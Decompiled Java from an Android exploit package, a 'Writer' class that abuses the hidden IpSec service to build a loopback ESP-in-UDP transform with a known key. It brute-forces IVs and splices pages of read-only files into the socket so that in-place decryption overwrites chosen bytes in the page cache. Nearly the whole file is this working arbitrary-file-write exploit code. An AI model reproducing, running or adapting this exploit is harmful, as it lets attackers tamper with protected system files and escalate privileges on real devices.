package q3;

import android.os.Binder;
import android.system.ErrnoException;
import android.system.Int64Ref;
import android.system.Os;
import android.system.OsConstants;
import java.io.File;
import java.io.FileDescriptor;
import java.io.RandomAccessFile;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.net.InetAddress;
import java.nio.file.Files;
import java.util.Arrays;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

/* JADX INFO: loaded from: assets/fugu/e2e.dex */
public class Writer {
    static Cipher AES = null;
    static Object[] KEEP = null;
    static byte[] KEYMAT = new byte[20];
    static final int MSG_MORE = 32768;
    static Object svc;

    static Class<?> C(String str) throws Exception {
        return Class.forName(str);
    }

    static Object call(String str, Class<?>[] clsArr, Object... objArr) throws Exception {
        try {
            return C("android.net.IIpSecService").getMethod(str, clsArr).invoke(svc, objArr);
        } catch (InvocationTargetException e2) {
            throw new RuntimeException(str + " -> " + e2.getCause());
        }
    }

    static int fi(Object obj, String str) throws Exception {
        Field declaredField = obj.getClass().getDeclaredField(str);
        declaredField.setAccessible(true);
        return declaredField.getInt(obj);
    }

    static int ks0(byte[] bArr) throws Exception {
        byte[] bArr2 = new byte[16];
        System.arraycopy(KEYMAT, 16, bArr2, 0, 4);
        System.arraycopy(bArr, 0, bArr2, 4, 8);
        bArr2[15] = 2;
        return AES.doFinal(bArr2)[0] & 255;
    }

    public static void main(String[] strArr) {
        try {
            run(strArr);
        } catch (Throwable th) {
            System.out.println("[!] " + th);
            th.printStackTrace(System.out);
        }
    }

    static void run(String[] strArr) throws Exception {
        RandomAccessFile randomAccessFile;
        Random random;
        FileDescriptor fileDescriptor;
        long j2;
        int length = strArr.length / 2;
        for (int i2 = 0; i2 < 20; i2++) {
            KEYMAT[i2] = (byte) (i2 + 65);
        }
        Cipher cipher = Cipher.getInstance("AES/ECB/NoPadding");
        AES = cipher;
        cipher.init(1, new SecretKeySpec(Arrays.copyOfRange(KEYMAT, 0, 16), "AES"));
        svc = C("android.net.IIpSecService$Stub").getMethod("asInterface", C("android.os.IBinder")).invoke(null, C("android.os.ServiceManager").getMethod("getService", String.class).invoke(null, "ipsec"));
        Class<?> clsC = C("android.os.IBinder");
        Binder binder = new Binder();
        Object objCall = call("openUdpEncapsulationSocket", new Class[]{Integer.TYPE, clsC}, 0, binder);
        int iFi = fi(objCall, "resourceId");
        int iFi2 = fi(objCall, "port");
        Object objCall2 = call("allocateSecurityParameterIndex", new Class[]{String.class, Integer.TYPE, clsC}, "127.0.0.1", Integer.valueOf(new Random().nextInt(65536) | (-559087616)), binder);
        int iFi3 = fi(objCall2, "resourceId");
        int iFi4 = fi(objCall2, "spi");
        Object objNewInstance = C("android.net.IpSecAlgorithm").getConstructor(String.class, byte[].class, Integer.TYPE).newInstance("rfc4106(gcm(aes))", KEYMAT, 128);
        Class<?> clsC2 = C("android.net.IpSecConfig");
        Object objNewInstance2 = clsC2.getDeclaredConstructor(new Class[0]).newInstance(new Object[0]);
        clsC2.getMethod("setMode", Integer.TYPE).invoke(objNewInstance2, 0);
        clsC2.getMethod("setSourceAddress", String.class).invoke(objNewInstance2, "127.0.0.1");
        clsC2.getMethod("setDestinationAddress", String.class).invoke(objNewInstance2, "127.0.0.1");
        clsC2.getMethod("setSpiResourceId", Integer.TYPE).invoke(objNewInstance2, Integer.valueOf(iFi3));
        clsC2.getMethod("setEncapType", Integer.TYPE).invoke(objNewInstance2, 2);
        clsC2.getMethod("setEncapSocketResourceId", Integer.TYPE).invoke(objNewInstance2, Integer.valueOf(iFi));
        clsC2.getMethod("setEncapRemotePort", Integer.TYPE).invoke(objNewInstance2, Integer.valueOf(iFi2));
        clsC2.getMethod("setAuthenticatedEncryption", C("android.net.IpSecAlgorithm")).invoke(objNewInstance2, objNewInstance);
        Object objCall3 = call("createTransform", new Class[]{clsC2, clsC, String.class}, objNewInstance2, binder, "com.android.shell");
        KEEP = new Object[]{svc, binder, objCall, objCall2, objNewInstance, objNewInstance2, objCall3};
        int i3 = length;
        System.out.println("[*] writer SA status=" + fi(objCall3, "status") + " spi=0x" + Integer.toHexString(iFi4) + " port=" + iFi2 + " files=" + i3);
        FileDescriptor fileDescriptorSocket = Os.socket(OsConstants.AF_INET, OsConstants.SOCK_DGRAM, 0);
        try {
            Os.setsockoptInt(fileDescriptorSocket, OsConstants.SOL_SOCKET, OsConstants.SO_SNDBUF, 4194304);
        } catch (Throwable th) {
        }
        Os.connect(fileDescriptorSocket, InetAddress.getByName("127.0.0.1"), iFi2);
        Random random2 = new Random(20929L);
        int i4 = 0;
        int i5 = 0;
        int i6 = 0;
        while (i5 < i3) {
            int i7 = i5 * 2;
            String str = strArr[i7];
            byte[] allBytes = Files.readAllBytes(new File(strArr[i7 + 1]).toPath());
            int length2 = allBytes.length / 5;
            FileDescriptor fileDescriptorOpen = Os.open(str, OsConstants.O_RDONLY, 0);
            RandomAccessFile randomAccessFile2 = new RandomAccessFile(str, "r");
            int i8 = i6;
            int i9 = 0;
            int i10 = i4;
            while (i9 < length2) {
                int i11 = i9 * 5;
                int i12 = i3;
                FileDescriptor fileDescriptor2 = fileDescriptorOpen;
                int i13 = length2;
                long j3 = (((long) allBytes[i11]) & 255) | ((((long) allBytes[i11 + 1]) & 255) << 8) | ((((long) allBytes[i11 + 2]) & 255) << 16) | ((255 & ((long) allBytes[i11 + 3])) << 24);
                int i14 = allBytes[i11 + 4] & 255;
                randomAccessFile2.seek(j3);
                int i15 = randomAccessFile2.read();
                if (i15 == i14) {
                    i8++;
                    randomAccessFile = randomAccessFile2;
                    random = random2;
                    fileDescriptor = fileDescriptor2;
                } else {
                    int i16 = (i14 ^ i15) & 255;
                    byte[] bArr = new byte[8];
                    int i17 = 0;
                    while (true) {
                        random2.nextBytes(bArr);
                        i17++;
                        if (ks0(bArr) != i16) {
                            RandomAccessFile randomAccessFile3 = randomAccessFile2;
                            long j4 = j3;
                            FileDescriptor fileDescriptor3 = fileDescriptor2;
                            Random random3 = random2;
                            if (i17 > 2000000) {
                                throw new RuntimeException("no IV @" + j4);
                            }
                            randomAccessFile2 = randomAccessFile3;
                            j3 = j4;
                            fileDescriptor2 = fileDescriptor3;
                            random2 = random3;
                        } else {
                            char c2 = 16;
                            byte[] bArr2 = new byte[16];
                            bArr2[0] = (byte) (iFi4 >>> 24);
                            bArr2[1] = (byte) (iFi4 >>> 16);
                            bArr2[2] = (byte) (iFi4 >>> 8);
                            bArr2[3] = (byte) iFi4;
                            bArr2[7] = 1;
                            System.arraycopy(bArr, 0, bArr2, 8, 8);
                            int i18 = 0;
                            while (true) {
                                byte[] bArr3 = bArr2;
                                char c3 = c2;
                                randomAccessFile = randomAccessFile2;
                                long j5 = j3;
                                FileDescriptor fileDescriptor4 = fileDescriptor2;
                                random = random2;
                                fileDescriptor = fileDescriptor4;
                                try {
                                    Os.sendto(fileDescriptorSocket, bArr2, 0, 16, MSG_MORE, null, 0);
                                    try {
                                        Os.sendfile(fileDescriptorSocket, fileDescriptor, new Int64Ref(j5), 17L);
                                        j2 = j5;
                                        try {
                                            Os.sendto(fileDescriptorSocket, new byte[0], 0, 0, 0, null, 0);
                                            i10++;
                                            if ((i10 & 63) != 0) {
                                                break;
                                            }
                                            Thread.sleep(1L);
                                            break;
                                        } catch (ErrnoException e2) {
                                            e = e2;
                                            ErrnoException errnoException = e;
                                            try {
                                                try {
                                                    Os.sendto(fileDescriptorSocket, new byte[0], 0, 0, 0, null, 0);
                                                } catch (Throwable th2) {
                                                }
                                            } catch (Throwable th3) {
                                            }
                                            i18++;
                                            if (i18 > 500) {
                                                throw errnoException;
                                            }
                                            Thread.sleep(2L);
                                            randomAccessFile2 = randomAccessFile;
                                            bArr2 = bArr3;
                                            c2 = c3;
                                            j3 = j2;
                                            fileDescriptor2 = fileDescriptor;
                                            random2 = random;
                                        }
                                    } catch (ErrnoException e3) {
                                        e = e3;
                                        j2 = j5;
                                    }
                                } catch (ErrnoException e4) {
                                    e = e4;
                                    j2 = j5;
                                }
                                Thread.sleep(2L);
                                randomAccessFile2 = randomAccessFile;
                                bArr2 = bArr3;
                                c2 = c3;
                                j3 = j2;
                                fileDescriptor2 = fileDescriptor;
                                random2 = random;
                            }
                        }
                    }
                }
                i9++;
                fileDescriptorOpen = fileDescriptor;
                randomAccessFile2 = randomAccessFile;
                length2 = i13;
                i3 = i12;
                random2 = random;
            }
            randomAccessFile2.close();
            Os.close(fileDescriptorOpen);
            i5++;
            i4 = i10;
            i6 = i8;
            random2 = random2;
        }
        System.out.println("[+] wrote=" + i4 + " skipped=" + i6);
    }
}
